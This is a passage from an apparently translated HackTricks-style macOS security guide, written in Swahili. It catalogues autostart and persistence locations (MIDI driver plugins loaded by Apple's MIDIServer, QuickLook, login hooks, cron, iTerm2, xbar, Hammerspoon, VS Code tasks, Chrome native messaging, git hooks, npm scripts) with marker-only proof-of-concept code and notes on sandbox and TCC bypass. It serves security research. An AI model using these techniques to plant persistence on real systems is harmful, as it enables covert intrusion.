  - **Kichochezi**: `MIDIServer` huanza (upya). Huanzishwa inapohitajika mara ya kwanza mchakato wowote unapotumia CoreMIDI (kufungua *Usanidi wa MIDI ya Sauti*, GarageBand, DAW, au ukurasa unaotumia WebMIDI)
- **`/Library/Audio/MIDI Drivers/*.plugin`**
  - Ruhusa za root zinahitajika
  - **Kichochezi**: sawa na hapo juu

#### <span class="translation-source-anchor" id="description--exploitation-5"></span>Maelezo na Unyonyaji

`MIDIServer` ya Apple (`/System/Library/Frameworks/CoreMIDI.framework/MIDIServer`) hupakia vifurushi vya **viendeshi** vya MIDI kutoka kwenye saraka za `Audio/MIDI Drivers`. Binari hii imetiwa sahihi na Apple, lakini inakuja na entitlement ya `com.apple.security.cs.disable-library-validation`, kwa hivyo itapakia kifurushi ambacho **hakijasainiwa au kimetiwa sahihi ya ad hoc na timu tofauti**, na hivyo kuruhusu utekelezaji wa msimbo ndani ya mchakato tofauti unaomilikiwa na Apple, **bila ruhusa za root**.<sup>[[53]](#references)</sup>

Imethibitishwa kwenye macOS 26 (ya kusoma tu):

```bash
# user-writable, no root needed
ls -ld ~/Library/"Audio/MIDI Drivers"            # exists, owned by the user
codesign -d --entitlements :- /System/Library/Frameworks/CoreMIDI.framework/MIDIServer 2>/dev/null \
  | grep disable-library-validation              # -> com.apple.security.cs.disable-library-validation
```

Kiendeshi ni kifurushi cha kawaida kinachotoa kiwanda cha `MIDIDriverInterface`; kuweka payload kwenye kiwanda/kijenzi husababisha kiendeshwe mara tu `MIDIServer` inapoorodhesha viendeshi. Kiunde, kiweke kama `~/Library/Audio/MIDI Drivers/Evil.plugin`, kisha kichochee kupakiwa bila kutoka kwenye akaunti au kuwasha upya:

```bash
# starts MIDIServer, which scans the driver directories
open -a "Audio MIDI Setup"
```

### <span class="translation-source-anchor" id="quicklook-plugins"></span>Programu-jalizi za QuickLook

Maelezo ya kiufundi: [https://theevilbit.github.io/beyond/beyond_0012/](https://theevilbit.github.io/beyond/beyond_0012/)<sup>[[8]](#references)</sup>

- Inafaa kwa kukwepa sandbox: [✅](https://emojipedia.org/check-mark-button)
- Kukwepa TCC: [🟠](https://emojipedia.org/large-orange-circle)
  - Unaweza kupata ufikiaji wa ziada wa TCC

#### <span class="translation-source-anchor" id="location-5"></span>Mahali

- `/System/Library/QuickLook`
- `/Library/QuickLook`
- `~/Library/QuickLook`
- `/Applications/AppNameHere/Contents/Library/QuickLook/`
- `~/Applications/AppNameHere/Contents/Library/QuickLook/`

#### <span class="translation-source-anchor" id="description--exploitation-6"></span>Maelezo na Unyonyaji

Programu-jalizi za QuickLook zinaweza kutekelezwa unapobofya **kuhakiki faili** (bonyeza upau wa nafasi faili ikiwa imechaguliwa kwenye Finder) na **programu-jalizi inayotumia aina hiyo ya faili** ikiwa imesakinishwa.<sup>[[8]](#references)</sup>

Inawezekana kukompili programu-jalizi yako ya QuickLook, kuiweka katika mojawapo ya maeneo yaliyotajwa awali ili ipakie, kisha uende kwenye faili inayotumika na ubonyeze upau wa nafasi ili kuiwasha.

Njia hizi zinarejelea vifurushi vya zamani vya `.qlgenerator`; [mwongozo wa usanifu wa Quick Look wa Apple](https://developer.apple.com/library/archive/documentation/UserExperience/Conceptual/Quicklook_Programming_Guide/Articles/QLArchitecture.html) unaeleza mpangilio wa utafutaji na aina za faili zinazolingana. **Viendelezi vya programu** vya sasa vya Quick Look huwekwa pamoja na programu na vina sheria tofauti za usajili na utekelezaji. Kuwepo kwa jenereta hakuthibitishi kwamba inachaguliwa kama aina au kwamba msimbo wake huendeshwa ndani ya Finder yenyewe. Njia ya zamani ya jenereta ilikaguliwa kupitia nyaraka na uwepo wa saraka; hakuna jenereta iliyosakinishwa au kupakiwa kwenye Mac ya utafiti.

### <span class="translation-source-anchor" id="loginlogout-hooks"></span>~~Vihamishi vya Kuingia/Kutoka~~

> [!CAUTION]
> Hili halikufanya kazi kwangu, iwe kwa kutumia LoginHook ya mtumiaji au LogoutHook ya root

**Makala**: [https://theevilbit.github.io/beyond/beyond_0022/](https://theevilbit.github.io/beyond/beyond_0022/)<sup>[[9]](#references)</sup>

- Husaidia kukwepa sandbox: [✅](https://emojipedia.org/check-mark-button)
- Kukwepa TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-6"></span>Mahali

- Unahitaji kuweza kutekeleza kitu kama `defaults write com.apple.loginwindow LoginHook /Users/$USER/hook.sh`
  - `Lo`imewekwa katika `~/Library/Preferences/com.apple.loginwindow.plist`

Vimeacha kutumika, lakini vinaweza kutumika kutekeleza amri mtumiaji anapoingia.<sup>[[9]](#references)</sup>

```bash
cat > $HOME/hook.sh << EOF
#!/bin/bash
echo 'My is: \`id\`' > /tmp/login_id.txt
EOF
chmod +x $HOME/hook.sh
defaults write com.apple.loginwindow LoginHook /Users/$USER/hook.sh
defaults write com.apple.loginwindow LogoutHook /Users/$USER/hook.sh
```

Mipangilio hii imehifadhiwa katika `/Users/$USER/Library/Preferences/com.apple.loginwindow.plist`

```bash
defaults read /Users/$USER/Library/Preferences/com.apple.loginwindow.plist
{
    LoginHook = "/Users/username/hook.sh";
    LogoutHook = "/Users/username/hook.sh";
    MiniBuddyLaunch = 0;
    TALLogoutReason = "Shut Down";
    TALLogoutSavesState = 0;
    oneTimeSSMigrationComplete = 1;
}
```

Ili kuifuta:

```bash
defaults delete com.apple.loginwindow LoginHook
defaults delete com.apple.loginwindow LogoutHook
```

Ya mtumiaji root imehifadhiwa katika **`/private/var/root/Library/Preferences/com.apple.loginwindow.plist`**

## <span class="translation-source-anchor" id="conditional-sandbox-bypass"></span>Kukwepa Sandbox kwa Masharti

> [!TIP]
> Hapa unaweza kupata maeneo ya kuanzia yanayofaa kwa **kukwepa sandbox** , yanayokuruhusu kutekeleza kitu kwa **kukiiandika kwenye faili** na **kutegemea hali zisizo za kawaida sana** , kama vile **programu mahususi zilizosakinishwa, vitendo vya mtumiaji “visivyo vya kawaida”** au mazingira.

### Cron

**Makala**: [https://theevilbit.github.io/beyond/beyond_0004/](https://theevilbit.github.io/beyond/beyond_0004/)<sup>[[10]](#references)</sup>

- Husaidia kukwepa sandbox: [✅](https://emojipedia.org/check-mark-button)
  - Hata hivyo, unahitaji kuweza kutekeleza programu ya `crontab`
  - Au uwe root
- Kukwepa TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-7"></span>Mahali

- **`/usr/lib/cron/tabs/`**
  - Ufikiaji wa moja kwa moja wa kuandika unahitaji root. Hakuna haja ya root ikiwa unaweza kutekeleza `crontab <file>`
  - **Kichochezi**: Ratiba iliyosakinishwa kwenye crontab. `at` na `periodic` ni mifumo tofauti iliyoelezwa hapa chini.

#### <span class="translation-source-anchor" id="description--exploitation-7"></span>Maelezo na Unyonyaji

Orodhesha kazi za cron za **mtumiaji wa sasa** kwa:

```bash
crontab -l
```

Faili ya plist ya launchd ya daemon ya cron ya mfumo ina ingizo la `QueueDirectories` la `/usr/lib/cron/tabs`; hapo ndipo crontab za watumiaji zilizosakinishwa huhifadhiwa. Kukagua crontab za watumiaji wengine kunahitaji root:

```bash
plutil -p /System/Library/LaunchDaemons/com.vix.cron.plist
ls -ld /usr/lib/cron/tabs
```

Katika akaunti ya majaribio inayoweza kutupwa, ingizo la cron la mtumiaji lenye alama pekee linaweza kusakinishwa kwa `crontab` na kuondolewa baada ya kuliona likifanya kazi. Kuendesha `crontab <file>` **hubadilisha crontab yote iliyopo ya akaunti**, kwa hiyo ihifadhi na uirejeshe ikiwa akaunti hiyo si ya majaribio:<sup>[[10]](#references)</sup>

```bash
lab=$(mktemp -d)
had_original=0
if crontab -l > "$lab/original" 2>/dev/null; then had_original=1; fi
cleanup_cron_poc() {
  if [ "$had_original" -eq 1 ]; then crontab "$lab/original"; else crontab -r; fi
  rm -r "$lab"
}
trap cleanup_cron_poc EXIT
printf '* * * * * /usr/bin/touch %s/ran\n' "$lab" > "$lab/new"
crontab "$lab/new"
sleep 65
test -e "$lab/ran" && echo 'cron fired'
```

### iTerm2

Maelezo ya kiufundi: [https://theevilbit.github.io/beyond/beyond_0002/](https://theevilbit.github.io/beyond/beyond_0002/)<sup>[[11]](#references)</sup>

- Inasaidia kukwepa sandbox: [✅](https://emojipedia.org/check-mark-button)
- Kukwepa TCC: [✅](https://emojipedia.org/check-mark-button)
  - iTerm2 ilikuwa imepewa ruhusa za TCC

#### <span class="translation-source-anchor" id="locations-2"></span>Maeneo

- **`~/Library/Application Support/iTerm2/Scripts/AutoLaunch`**
  - **Kichochezi**: Anzisha iTerm2 ikiwa na hati ya API ya Python inayostahiki kwenye folda hiyo
- **`~/Library/Application Support/iTerm2/Scripts/AutoLaunch.scpt`**
  - **Kichochezi**: Anzisha iTerm2; ndoano ya uanzishaji ya AppleScript imeelezwa kando
- **`~/Library/Preferences/com.googlecode.iterm2.plist`**
  - **Kichochezi**: Unda kipindi kwa kutumia profaili ambayo amri au maandishi yake ya awali huanzisha mzigo wa utekelezaji

#### <span class="translation-source-anchor" id="description--exploitation-8"></span>Maelezo na Unyonyaji

[Mwongozo wa sasa wa iTerm2 wa API ya Python](https://iterm2.com/python-api/tutorial/running.html#auto-run-scripts) unaeleza hati za **Python** zinazotekelezwa kiotomatiki katika `~/Library/Application Support/iTerm2/Scripts/AutoLaunch`. Hauonyeshi kuwa faili yoyote ya `.sh` inayoweza kutekelezwa katika folda hiyo itaendeshwa. Kwa akaunti ya majaribio inayoweza kutupwa, hifadhi hili kama `~/Library/Application Support/iTerm2/Scripts/AutoLaunch/ht-marker.py`:

```python
import iterm2
from pathlib import Path

async def main(connection):
    Path('/tmp/ht-iterm-autolaunch-marker').touch()

iterm2.run_until_complete(main)
```

[Mwongozo wa sasa wa iTerm2 wa AppleScript](https://iterm2.com/documentation-scripting.html) unaeleza kando `~/Library/Application Support/iTerm2/Scripts/AutoLaunch.scpt`, na njia ya ziada ya zamani `~/Library/Application Support/iTerm/Scripts/AutoLaunch.scpt` iwapo folda ya kisasa haipo. Hati ya AppleScript yenye alama pekee ni:

```applescript
do shell script "touch /tmp/iterm2-autolaunchscpt"
```

Mifano hii ya hati ilikaguliwa kwa kulinganisha na nyaraka za iTerm2, lakini haikuendeshwa katika kipindi cha eneo-kazi kinachotumika. Baada ya kuijaribu katika akaunti ya majaribio inayoweza kutupwa, ondoa hati ya majaribio na `/tmp/ht-iterm-autolaunch-marker` au `/tmp/iterm2-autolaunchscpt`, mtawalia.

Mapendeleo ya iTerm2 yaliyopo katika **`~/Library/Preferences/com.googlecode.iterm2.plist`** yanaweza kubainisha amri ya profaili au maandishi ya awali. Maandishi hayo ya mwisho huandikwa kwenye kipindi; utekelezaji hutegemea ganda kuyatafsiri. [Nyaraka za profaili za iTerm2](https://iterm2.com/documentation-preferences-profiles-general.html) zinaeleza amri inayoendeshwa kipindi kipya kinapoundwa kwa kutumia profaili hiyo.

Mpangilio huu unaweza kusanidiwa katika mipangilio ya iTerm2:

<figure><img src="../images/image (37).png" alt="" width="563"><figcaption></figcaption></figure>

Na amri inaonekana kwenye mapendeleo:

```bash
plutil -p com.googlecode.iterm2.plist
{
  [...]
  "New Bookmarks" => [
    0 => {
      [...]
      "Initial Text" => "touch /tmp/iterm-start-command"
```

Kwa tathmini salama, kagua wasifu uliochaguliwa katika mipangilio ya iTerm2 au usome nakala ya faili yake ya mapendeleo. Kubadilisha `Initial Text` katika wasifu unaotumika kungeathiri vipindi vya mtumiaji, kwa hiyo hakuna mapendeleo yaliyobadilishwa kwenye Mac ya utafiti.

### xbar

Maelezo: [https://theevilbit.github.io/beyond/beyond_0007/](https://theevilbit.github.io/beyond/beyond_0007/)<sup>[[12]](#references)</sup>

- Hufaa kukwepa sandbox: [✅](https://emojipedia.org/check-mark-button)
  - Lakini xbar lazima iwe imesakinishwa
- Kukwepa TCC: [✅](https://emojipedia.org/check-mark-button)
  - Huomba ruhusa za Ufikivu

#### <span class="translation-source-anchor" id="location-8"></span>Mahali

- **`~/Library/Application\ Support/xbar/plugins/`**
  - **Kichochezi**: xbar inapotekelezwa

#### <span class="translation-source-anchor" id="description-1"></span>Maelezo

Ikiwa programu maarufu ya [**xbar**](https://github.com/matryer/xbar) imesakinishwa, inawezekana kuandika hati ya shell katika **`~/Library/Application\ Support/xbar/plugins/`** , ambayo itatekelezwa xbar inapoanzishwa:<sup>[[12]](#references)</sup>

```bash
cat > "$HOME/Library/Application Support/xbar/plugins/a.sh" << EOF
#!/bin/bash
touch /tmp/xbar
EOF
chmod +x "$HOME/Library/Application Support/xbar/plugins/a.sh"
```

### Hammerspoon

**Maelezo**: [https://theevilbit.github.io/beyond/beyond_0008/](https://theevilbit.github.io/beyond/beyond_0008/)<sup>[[13]](#references)</sup>

- Hufaa kukwepa sandbox: [✅](https://emojipedia.org/check-mark-button)
  - Lakini Hammerspoon lazima iwe imesakinishwa
- Kukwepa TCC: [✅](https://emojipedia.org/check-mark-button)
  - Huomba ruhusa za Ufikivu

#### <span class="translation-source-anchor" id="location-9"></span>Mahali

- **`~/.hammerspoon/init.lua`**
  - **Kichochezi**: hammerspoon inapotekelezwa

#### <span class="translation-source-anchor" id="description-2"></span>Maelezo

[**Hammerspoon**](https://github.com/Hammerspoon/hammerspoon) hutumika kama jukwaa la uotomatishaji wa **macOS**, likitumia **LUA scripting language** katika utendakazi wake. Hasa, inasaidia kuunganisha msimbo kamili wa AppleScript na kutekeleza hati za shell, hivyo kupanua kwa kiasi kikubwa uwezo wake wa uandishi wa hati.<sup>[[13]](#references)</sup>

Programu hutafuta faili moja, `~/.hammerspoon/init.lua`, na inapowashwa hati hiyo hutekelezwa.

```bash
mkdir -p "$HOME/.hammerspoon"
cat > "$HOME/.hammerspoon/init.lua" << EOF
hs.execute("/Applications/iTerm.app/Contents/MacOS/iTerm2")
EOF
```

### BetterTouchTool

- Inafaa kwa kukwepa sandbox: [✅](https://emojipedia.org/check-mark-button)
  - Lakini BetterTouchTool lazima iwe imesakinishwa
- Kukwepa TCC: [✅](https://emojipedia.org/check-mark-button)
  - Huomba ruhusa za Automation-Shortcuts na Accessibility

#### <span class="translation-source-anchor" id="location-10"></span>Mahali

- Faili ya hati **ambayo tayari imerejelewa** na mipangilio ya BetterTouchTool iliyowezeshwa, au usanidi wa mipangilio hiyo chini ya `~/Library/Application Support/BetterTouchTool/`. Njia halisi ya hati hutegemea jinsi mipangilio hiyo ilivyosaniwa.

[Marejeleo ya vitendo vya BetterTouchTool](https://docs.folivora.ai/docs/actions/action-definitions/) yanaeleza vitendo vya hati za shell na amri za chinichini. Tukio lililosanidiwa la kibodi, kipanya, mguso, wijeti au aina nyingine lazima litokee wakati mpangilio husika unatumika; [mwongozo wake wa vichochezi](https://docs.folivora.ai/docs/configuration/new-trigger/) unaonyesha uoanishaji huu. Faili ya nasibu katika saraka ya usaidizi wa programu si kichochezi. Kitendo kilichosanidiwa tayari kinachopakia hati ya nje inayoweza kuandikwa ni shabaha finyu zaidi ya kuandika ili kutekeleza. Msimbo hutekelezwa kwa kutumia akaunti ya mtumiaji wa BetterTouchTool, kwa kuzingatia ruhusa zake halisi za macOS. BetterTouchTool haikuwepo kwenye `/Applications` kwenye Mac ya utafiti, kwa hiyo hakuna mpangilio uliobadilishwa au kutekelezwa hapo.

### Alfred

- Inafaa kwa kukwepa sandbox: [✅](https://emojipedia.org/check-mark-button)
  - Lakini Alfred lazima iwe imesakinishwa
- Kukwepa TCC: [✅](https://emojipedia.org/check-mark-button)
  - Huomba ruhusa za Automation, Accessibility na hata ufikiaji kamili wa diski

#### <span class="translation-source-anchor" id="location-11"></span>Mahali

- Hati au faili **ambayo tayari imerejelewa** na mtiririko wa kazi wa Alfred uliosakinishwa, au mtiririko huo wa kazi ndani ya saraka ya `Alfred.alfredpreferences` iliyosanidiwa na mtumiaji. Saraka ya mapendeleo inaweza kusawazishwa na si njia maalum inayotumika kila mahali.

[Mwongozo wa mitiririko ya kazi ya Alfred](https://www.alfredapp.com/help/workflows/) unaeleza sharti la Powerpack na usakinishaji kupitia kiolesura chake. Kitufe cha mkato, neno kuu au kichochezi kingine kilichosanidiwa cha mtiririko wa kazi uliosakinishwa lazima kiwashwe; [mfano wa kitufe cha mkato wa Alfred](https://www.alfredapp.com/help/workflows/triggers/hotkey/creating-a-hotkey-workflow/) unaonyesha kitendo cha hati. [Marejeleo ya mazingira ya Alfred](https://www.alfredapp.com/help/workflows/script-environment-variables/) yanaonyesha njia ya mapendeleo iliyochaguliwa kama `alfred_preferences`. Kuweka faili ya mtiririko wa kazi ambayo haijasajiliwa kwenye saraka yoyote hakuthibitishi kwamba itasakinishwa au kutekelezwa. Msimbo hutekelezwa kama mtumiaji aliyeingia wa Alfred, ukiwa na ruhusa zake halisi za macOS. Alfred haikuwepo kwenye `/Applications` kwenye Mac ya utafiti, kwa hivyo njia hii ilitathminiwa kwa kutumia nyaraka pekee.

### <span class="translation-source-anchor" id="raycast-script-commands-and-extension-refresh"></span>Amri za Hati za Raycast na uonyeshaji upya wa viendelezi

- **Lengo la kuandika:** Hati inayoweza kutekelezwa katika saraka **ambayo tayari imeongezwa** kwenye Mipangilio ya Raycast → Amri za Hati. Raycast haichanganui saraka mpya iliyoundwa kiholela. [Mwongozo wa Amri za Hati za Raycast](https://manual.raycast.com/script-commands) unaeleza jinsi ya kusajili saraka.
- **Kichochezi na utambulisho:** Mtumiaji huendesha amri iliyo kwenye faharasa, njia ya mkato ya kibodi iliyosanidiwa au mbadala huiendesha, au Raycast huonyesha upya hati ya `inline` kwa muda uliosanidiwa wa `@raycast.refreshTime`. Hati hutekelezwa kupitia kitafsiri chake kama mtumiaji aliyeingia wa Raycast. [Marejeleo ya metadata ya chanzo](https://github.com/raycast/script-commands#metadata) yanaweka kikomo cha uonyeshaji upya wa kiotomatiki kwa amri za inline, na [manifesti ya viendelezi ya Raycast](https://github.com/raycast/extensions/blob/main/docs/information/manifest.md) inaunga mkono kando `interval` kwa amri za viendelezi zilizosakinishwa za `no-view` au `menu-bar`. Kuongeza tu amri ya kawaida ya hati hakuiwekei ratiba.

Kwa akaunti ya muda yenye saraka ya hati iliyosajiliwa, hati ya inline yenye alama pekee ni:

```bash
#!/bin/bash
# @raycast.schemaVersion 1
# @raycast.title Auto-start marker
# @raycast.mode inline
# @raycast.refreshTime 1m
/usr/bin/touch /tmp/ht-raycast-refresh-marker
echo ready
```

Ihifadhi kwenye saraka iliyosajiliwa, iweke iweze kutekelezwa, kisha uiruhusu Raycast iionyeshe upya. Kisha ondoa faili hiyo na `/tmp/ht-raycast-refresh-marker`. Raycast haikupatikana kwa jina lake la kawaida la `/Applications` kwenye Mac ya utafiti, kwa hivyo maelezo haya yanaungwa mkono na nyaraka na hayakujaribiwa hapa. Ruhusa za Ufikivu, Uendeshaji Kiotomatiki na ufikiaji wa faili bado hutegemea vidokezo vya ruhusa vya macOS.

### <span class="translation-source-anchor" id="visual-studio-code-automatic-workspace-tasks"></span>Kazi za kiotomatiki za workspace za Visual Studio Code

- **Lengo la kuandika:** `.vscode/tasks.json` ndani ya workspace ambayo mtumiaji atafungua.
- **Kichochezi:** Kufungua workspace hiyo katika VS Code, lakini tu ikiwa folda imeaminiwa **na** kazi za kiotomatiki zimeruhusiwa. Workspace isiyoaminiwa haiendeshi kamwe kazi za kiotomatiki; mipangilio chaguomsingi humwuliza mtumiaji kabla ya utekelezaji wa kwanza wa kiotomatiki. [Nyaraka za kazi za VS Code](https://code.visualstudio.com/docs/debugtest/tasks#_run-behavior) na [nyaraka za Uaminifu wa Workspace](https://code.visualstudio.com/docs/editing/workspaces/workspace-trust) zinaeleza masharti hayo yote mawili.
- **Utambulisho wa utekelezaji:** Akaunti ya mtumiaji wa VS Code, kupitia mchakato wa kazi uliosanidiwa. Huu ni utekelezaji mahususi wa programu, si udumishaji wa wakati wa kuingia.

Katika **workspace mpya ya muda**, weka kazi hii yenye alama pekee kwenye `.vscode/tasks.json`:

```json
{
  "version": "2.0.0",
  "tasks": [
    {
      "label": "autostart-marker",
      "type": "process",
      "command": "/usr/bin/touch",
      "args": ["${workspaceFolder}/.autostart-task-ran"],
      "problemMatcher": [],
      "runOptions": { "runOn": "folderOpen" }
    }
  ]
}
```

Baada ya kufungua workspace iliyoaminiwa na kuruhusu kazi za kiotomatiki, angalia kama `.autostart-task-ran` ipo. Ondoa ingizo la kazi na alama ili kusafisha. **Hili lilihakikiwa kwa kutumia nyaraka za Microsoft na kifurushi kilichosakinishwa cha VS Code 1.139.1; halikuendeshwa katika kipindi hai cha eneo-kazi.**

### <span class="translation-source-anchor" id="chrome-native-messaging-hosts"></span>Wapangishi wa ujumbe asilia wa Chrome

- **Lengo la kuandika:** `~/Library/Application Support/Google/Chrome/NativeMessagingHosts/<host-name>.json` kwa mtumiaji wa sasa, au `/Library/Google/Chrome/NativeMessagingHosts/<host-name>.json` kwa watumiaji wote (unahitaji ruhusa za msimamizi kuandika). Chromium na Chrome for Testing hutumia saraka tofauti; tazama [jedwali la sasa la njia za Chrome](https://developer.chrome.com/docs/extensions/develop/concepts/native-messaging#native-messaging-host-location).
- **Kichochezi:** Kiendelezi cha Chrome kilichosakinishwa chenye ruhusa ya `nativeMessaging` kinaita `chrome.runtime.connectNative()` au `chrome.runtime.sendNativeMessage()` kwa kutumia jina halisi la seva pangishi kwenye faili ya manifest. Kisha Chrome huanzisha programu ya seva pangishi. Kufungua Chrome pekee hakuendeshi seva pangishi mpya ya asili kiholela; kuunda faili ya manifest bila kiendelezi kinachoita hakufanyi chochote. [Mwongozo wa Chrome wa ujumbe asilia](https://developer.chrome.com/docs/extensions/develop/concepts/native-messaging) unaeleza mawasiliano haya ya awali.
- **Utambulisho wa utekelezaji:** Akaunti ya mtumiaji wa Chrome. Faili ya manifest lazima itaje njia kamili ya programu inayotekelezeka na iruhusu wazi asili ya kiendelezi kinachoita.

Katika akaunti ya kivinjari ya majaribio inayoweza kutupwa iliyo na kiendelezi cha majaribio, jozi ifuatayo ya faili huonyesha kiungo kati ya kuandika na kutekeleza. Jina la faili ya manifest lazima lilingane na `name` yake, na `TEST_EXTENSION_ID` lazima ibadilishwe na kitambulisho halisi cha kiendelezi hicho:

```json
{
  "name": "org.hacktricks.marker",
  "description": "Native messaging marker test",
  "path": "/absolute/path/to/ht-native-host.sh",
  "type": "stdio",
  "allowed_origins": ["chrome-extension://TEST_EXTENSION_ID/"]
}
```

Hifadhi JSON hii kama `~/Library/Application Support/Google/Chrome/NativeMessagingHosts/org.hacktricks.marker.json`. Programu inayotekelezeka ya alama pekee kwenye `path` ya manifest inaweza kuwa na:

```sh
#!/bin/sh
/usr/bin/touch "$HOME/Library/Caches/ht-native-host-ran"
exit 0
```

Baada ya kiendelezi cha majaribio kuita `chrome.runtime.sendNativeMessage('org.hacktricks.marker', {ping: 1})` kutoka kwa service worker yake au ukurasa wa kiendelezi, alama huthibitisha kuwa seva pangishi imeanza. Seva pangishi hii ya kiwango cha chini haitekelezi itifaki ya Chrome ya majibu yenye kiambishi cha urefu, kwa hivyo kiendelezi kinaweza kuripoti hitilafu ya ujumbe baada ya alama kuandikwa. Ondoa faili ya manifest, seva pangishi na alama za majaribio ili kufanya usafi. Kwenye macOS 26.5.2, programu ya Chrome na saraka zote mbili za manifest zilikuwepo; **wasifu amilifu wa Chrome haukubadilishwa wala kujaribiwa**.

### <span class="translation-source-anchor" id="karabiner-elements-key-event-commands"></span>Amri za matukio ya vitufe za Karabiner-Elements

- **Lengo la kuandika:** `~/.config/karabiner/karabiner.json` katika akaunti ambayo Karabiner-Elements imesakinishwa na inaendeshwa. [Mwongozo wa Karabiner kuhusu mahali pa faili](https://karabiner-elements.pqrs.org/docs/json/location/) unasema programu hufuatilia na kupakia upya faili hii baada ya kuandikwa. Faili za JSON katika `assets/complex_modifications` ni mipangilio-tayari inayoweza kuingizwa tu; kuandika faili hapo pekee hakuwezeshi kanuni.
- **Kichochezi:** Tukio la kitufe lililosanidiwa baada ya kanuni kuanza kutumika. [Rejeleo la `to.shell_command`](https://karabiner-elements.pqrs.org/docs/json/complex-modifications-manipulator-definition/to/shell-command/) linaeleza utekelezaji wa amri. Huu si utekelezaji wa msimbo wakati wa kuingia au kila faili inapoandikwa.
- **Utambulisho wa utekelezaji:** Mtumiaji aliyeingia anayeendesha mchakato wa mtumiaji wa Karabiner. Ruhusa zake yenyewe na ufikiaji wowote wa TCC hutegemea programu na toleo.

Kwa akaunti ya majaribio inayoweza kutupwa, ongeza kifaa hiki cha kanuni kwenye safu ya `complex_modifications.rules` ya wasifu uliochaguliwa katika `karabiner.json`, huku ukihifadhi sehemu nyingine za wasifu huo. Bonyeza F18 ili kuunda alama isiyo na madhara, kisha ondoa kanuni hii na alama hiyo. Kuchagua F18 huepusha kubadilisha kitufe cha kawaida cha kuandika:

```json
{
  "description": "Write a marker on F18",
  "manipulators": [
    {
      "type": "basic",
      "from": { "key_code": "f18" },
      "to": [
        { "shell_command": "/usr/bin/touch /tmp/ht-karabiner-f18" }
      ]
    }
  ]
}
```

Karabiner-Elements haikusakinishwa katika `/Applications` kwenye mashine ya majaribio ya macOS 26.5.2, kwa hivyo huu ni PoC unaotegemea nyaraka badala ya matokeo ya utekelezaji wa ndani.

### <span class="translation-source-anchor" id="git-hooks-in-a-local-repository"></span>Git hooks katika hazina ya ndani

- **Lengo la kuandika:** Hook inayotekelezeka kama vile `<repo>/.git/hooks/post-checkout`. Ikiwa `core.hooksPath` tayari imewekwa, tumia saraka hiyo iliyosanidiwa badala yake. Hook iliyowasilishwa kama faili ya kawaida ya msimbo chanzo inayofuatiliwa haiwekwi kiotomatiki kwenye nakala iliyoundwa.
- **Kichochezi:** Operesheni inayolingana ya Git. Kwa mfano, `post-checkout` huendeshwa baada ya `git checkout` au `git switch`, na inaweza pia kuendeshwa baada ya kuunda nakala au worktree. [Rejeleo la Git kuhusu hooks](https://git-scm.com/docs/githooks) linaorodhesha matukio na sharti la biti ya utekelezaji; [`core.hooksPath`](https://git-scm.com/docs/git-config#Documentation/git-config.txt-corehooksPath) hubadilisha saraka ya kutafutwa.
- **Utambulisho wa utekelezaji:** Akaunti inayoendesha Git. Hook inaweza kutekelezwa tu ikiwa saraka ya hooks inayotumika ya hazina inaweza kuandikiwa na mhusika na mtumiaji baadaye anafanya operesheni husika ya Git.

PoC hii ya alama pekee huunda hazina ya majaribio inayoweza kutupwa kabisa, husakinisha hook moja, na kubadilisha tawi. Ilitekelezwa kwa mafanikio kwa Apple Git 2.50.1 kwenye macOS 26.5.2:

```bash
lab=$(mktemp -d)
git -C "$lab" init -q
git -C "$lab" -c user.name=Test -c user.email=test@example.invalid \
  commit --allow-empty -qm baseline
cat > "$lab/.git/hooks/post-checkout" <<EOF
#!/bin/sh
/usr/bin/touch "$lab/ran"
EOF
chmod 700 "$lab/.git/hooks/post-checkout"
git -C "$lab" checkout -qb probe
test -e "$lab/ran" && echo 'post-checkout fired'
rm -r "$lab"
```

### <span class="translation-source-anchor" id="npm-lifecycle-scripts-in-a-project"></span>Skripti za mzunguko wa maisha wa npm katika mradi

- **Lengo la kuandikia:** Ramani ya `scripts` katika `package.json` ya mradi unaoweza kuandikiwa, au kifurushi cha utegemezi kilichosakinishwa ambacho hati yake ya mzunguko wa maisha itaendeshwa na mtumiaji. Hii ni ndoano ya mtiririko wa kazi wa uendelezaji, si utekelezaji unaotokana na kufungua saraka.
- **Kichochezi na utambulisho:** Baadaye, `npm install` au `npm ci` ikiwa hati za mzunguko wa maisha zimeruhusiwa huendesha `preinstall`, `install` na `postinstall` kama mtumiaji anayeendesha npm. `npm run <name>` ya kawaida pia huendesha hati zinazolingana za `pre<name>` na `post<name>`. [Rejeleo la mzunguko wa maisha la npm](https://docs.npmjs.com/cli/v11/using-npm/scripts) linaorodhesha matukio; [`ignore-scripts`](https://docs.npmjs.com/cli/v11/commands/npm-install#ignore-scripts) inaweza kuzuia hati za mzunguko wa maisha ya usakinishaji. Mipangilio ya toleo na sera inaweza kubadilisha kinachoruhusiwa, kwa hiyo angalia toleo la npm lengwa.

PoC hii ya alama pekee iliendeshwa kwa npm ya ndani katika saraka tupu ya muda. Haipakui vitegemezi wala kubadilisha mradi wa mtumiaji:

```bash
lab=$(mktemp -d)
cat > "$lab/package.json" <<'EOF'
{"name":"ht-autostart-marker","version":"1.0.0","private":true,
 "scripts":{"preinstall":"touch marker-preinstall","postinstall":"touch marker-postinstall"}}
EOF
(cd "$lab" && npm install --ignore-scripts=false --no-audit --no-fund --offline)
test -e "$lab/marker-preinstall" && test -e "$lab/marker-postinstall" && echo 'both lifecycle hooks fired'
rm -r "$lab"
```

Hii ni tofauti na faili za uanzishaji wa mkalimani wa Python: npm lazima ifanye kitendo husika cha kusakinisha au kuendesha, ilhali msimbo wa Python wa `site` unaweza kupakiwa wakati wa uanzishaji wa kawaida wa mkalimani. Lengo la jumla la `Makefile` na ufafanuzi wa kazi za ujenzi vilevile huhitaji mtumiaji au zana iliyosanidiwa tayari kuita lengo hilo; si njia huru za kujianzisha kiotomatiki katika mfumo wa uendeshaji.

### <span class="translation-source-anchor" id="vim-startup-configuration"></span>Mipangilio ya uanzishaji wa Vim

- **Lengo la kuandikia:** `~/.vimrc` ya mtumiaji atakayeanzisha Vim (au faili nyingine ya uanzishaji iliyochaguliwa kulingana na mpangilio wa uanzishaji wa Vim). [Marejeo ya uanzishaji wa Vim](https://vimhelp.org/starting.txt.html) yanaeleza faili na vibatilishi vya `VIMINIT`/`EXINIT`.
- **Kichochezi:** Uanzishaji wa kawaida wa Vim baadaye unaopakia usanidi huu. `-u NONE` ya Vim huruka vimrc ya mtumiaji. Huu ni utekelezaji mahususi wa kihariri, si kichochezi cha kuingia kwenye mfumo wa uendeshaji.
